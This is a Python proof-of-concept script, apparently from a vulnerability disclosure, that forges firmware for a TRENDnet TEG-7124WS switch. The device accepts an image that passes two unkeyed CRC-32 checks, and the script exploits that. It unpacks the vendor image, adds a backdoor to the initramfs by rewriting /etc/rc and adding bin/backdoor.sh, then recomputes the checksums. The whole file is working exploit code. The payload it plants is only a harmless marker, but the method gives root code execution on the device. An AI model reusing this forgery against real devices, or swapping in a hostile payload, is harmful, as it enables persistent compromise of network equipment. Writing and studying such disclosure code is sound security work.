#!/usr/bin/env python3
"""B12-27 PoC: forge a TRENDnet TEG-7124WS firmware image that the device accepts without any signature.

The only integrity checks the vendor tool chain performs on a .imag are two CRC-32 values
(both the plain reflected CRC-32 polynomial 0xEDB88320, initial state 0, no final XOR):

    hdr[0x18] "Data crc"   = crc32_raw0(payload)                    payload = everything after the 64-byte header (a tar)
    hdr[0x04] "header crc" = crc32_raw0(header with hdr[0x04] = 0)  header  = first 64 bytes

Both are unkeyed checksums, so anybody can recompute them for an arbitrary payload.
This script rebuilds the vendor image with a backdoored initramfs (an extra marker file and one
extra line in /etc/rc), recomputes the two CRCs and writes forged.imag.

Usage: make_forged_image.py <vendor.imag> <out_dir>
"""
import sys, os, io, struct, zlib, lzma, tarfile, hashlib


def crc32_raw0(buf, crc=0):
    """Reflected CRC-32 (poly 0xEDB88320) with raw state `crc`, no pre/post inversion (CreateImage's crc32)."""
    return (zlib.crc32(buf, (~crc) & 0xFFFFFFFF) ^ 0xFFFFFFFF) & 0xFFFFFFFF


def cpio_newc(entries):
    out = bytearray()
    for ino, (name, mode, data) in enumerate(entries, start=1):
        nb = name.encode() + b"\0"
        fields = (ino, mode, 0, 0, 1, 0, len(data), 0, 0, 0, 0, len(nb), 0)
        out += b"070701" + b"".join(b"%08X" % v for v in fields)
        out += nb
        out += b"\0" * ((4 - len(out) % 4) % 4)
        out += data
        out += b"\0" * ((4 - len(out) % 4) % 4)
    fields = (0, 0, 0, 0, 1, 0, 0, 0, 0, 0, 0, 11, 0)
    out += b"070701" + b"".join(b"%08X" % v for v in fields) + b"TRAILER!!!\0"
    out += b"\0" * ((4 - len(out) % 4) % 4)
    return bytes(out)


def read_cpio_file(cpio, wanted):
    p = 0
    while p + 110 <= len(cpio) and cpio[p:p + 6] == b"070701":
        f = [int(cpio[p + 6 + i * 8:p + 14 + i * 8], 16) for i in range(13)]
        namesize, filesize = f[11], f[6]
        name = cpio[p + 110:p + 110 + namesize - 1].decode()
        dstart = p + 110 + namesize
        dstart += (4 - dstart % 4) % 4
        if name == wanted:
            return cpio[dstart:dstart + filesize]
        p = dstart + filesize
        p += (4 - p % 4) % 4
        if name == "TRAILER!!!":
            break
    return None


def main():
    src, outdir = sys.argv[1], sys.argv[2]
    os.makedirs(outdir, exist_ok=True)
    imag = open(src, "rb").read()
    hdr = bytearray(imag[:64])
    tar_bytes = imag[64:]
    # sanity: the vendor image must satisfy the two CRC rules we are about to abuse
    assert crc32_raw0(tar_bytes) == struct.unpack(">I", hdr[0x18:0x1c])[0], "data crc rule mismatch"
    h2 = bytearray(hdr)
    h2[4:8] = b"\0\0\0\0"
    assert crc32_raw0(bytes(h2)) == struct.unpack(">I", hdr[4:8])[0], "header crc rule mismatch"

    # --- unpack the inner tar, locate the .bix
    tf = tarfile.open(fileobj=io.BytesIO(tar_bytes))
    members = {m.name: m for m in tf.getmembers()}
    bix = tf.extractfile("image/series_vmlinux.bix").read()
    bh = bytearray(bix[:64])
    blob = lzma.decompress(bix[64:], format=lzma.FORMAT_ALONE)
    off = blob.find(b"\x1f\x8b\x08", 0x400000)
    kern, gz = blob[:off], blob[off:]
    cpio = zlib.decompressobj(31).decompress(gz)
    assert cpio[:6] == b"070701"
    print("kernel part %d bytes, initramfs cpio %d bytes at 0x%x" % (len(kern), len(cpio), off))

    # --- backdoor: extra init script + marker file, appended as a second (concatenated) cpio archive.
    #     The Linux initramfs unpacker processes concatenated archives in order; later files overwrite earlier ones.
    etc_rc = read_cpio_file(cpio, "etc/rc")
    assert etc_rc is not None and etc_rc.startswith(b"#!/bin/sh\n")
    marker = b'echo "[B12-27-PoC] ATTACKER FIRMWARE BOOTED: arbitrary root code execution" > /dev/console\n'
    new_rc = etc_rc.replace(b"#!/bin/sh\n", b"#!/bin/sh\n" + marker, 1)
    extra = cpio_newc([
        ("etc/rc", 0o100755, new_rc),
        ("backdoor_marker.txt", 0o100644,
         b"B12-27 PoC: this file was injected by an attacker who only recomputed CRC-32 values.\n"),
        ("bin/backdoor.sh", 0o100755,
         b"#!/bin/sh\n# attacker payload (harmless PoC marker)\necho backdoor > /dev/console\n"),
    ])
    new_cpio = cpio + b"\0" * ((4 - len(cpio) % 4) % 4) + extra
    co = zlib.compressobj(6, zlib.DEFLATED, 31)
    new_gz = co.compress(new_cpio) + co.flush()
    new_blob = kern + new_gz
    new_lz = lzma.compress(new_blob, format=lzma.FORMAT_ALONE,
                           filters=[{"id": lzma.FILTER_LZMA1, "preset": 6, "dict_size": 0x02000000}])
    # --- rebuild the .bix header exactly like the vendor tool does (standard zlib CRC-32 here)
    bh[0x0c:0x10] = struct.pack(">I", len(new_lz))
    bh[0x18:0x1c] = struct.pack(">I", zlib.crc32(new_lz) & 0xFFFFFFFF)
    bh[4:8] = b"\0\0\0\0"
    bh[4:8] = struct.pack(">I", zlib.crc32(bytes(bh)) & 0xFFFFFFFF)
    new_bix = bytes(bh) + new_lz
    open(os.path.join(outdir, "forged_series_vmlinux.bix"), "wb").write(new_bix)

    # --- rebuild the inner tar with the forged .bix and the vendor's own helper scripts / support list
    buf = io.BytesIO()
    with tarfile.open(fileobj=buf, mode="w", format=tarfile.PAX_FORMAT) as out:
        for name, m in members.items():
            if not m.isfile():
                continue
            data = new_bix if name == "image/series_vmlinux.bix" else tf.extractfile(m).read()
            ti = tarfile.TarInfo(name)
            ti.size = len(data)
            ti.mode = m.mode
            ti.mtime = m.mtime
            ti.uid = m.uid
            ti.gid = m.gid
            ti.uname = m.uname
            ti.gname = m.gname
            out.addfile(ti, io.BytesIO(data))
    new_tar = buf.getvalue()
    # --- forge the .imag header: same magic/vendor/version/module, recomputed length + 2 CRCs
    hdr[0x0c:0x10] = struct.pack(">I", len(new_tar))
    hdr[0x18:0x1c] = struct.pack(">I", crc32_raw0(new_tar))
    hdr[4:8] = b"\0\0\0\0"
    hdr[4:8] = struct.pack(">I", crc32_raw0(bytes(hdr)))
    forged = bytes(hdr) + new_tar
    open(os.path.join(outdir, "forged.imag"), "wb").write(forged)
    for f in ("forged.imag", "forged_series_vmlinux.bix"):
        p = os.path.join(outdir, f)
        print(f, os.path.getsize(p), "bytes sha256", hashlib.sha256(open(p, "rb").read()).hexdigest())


if __name__ == "__main__":
    main()
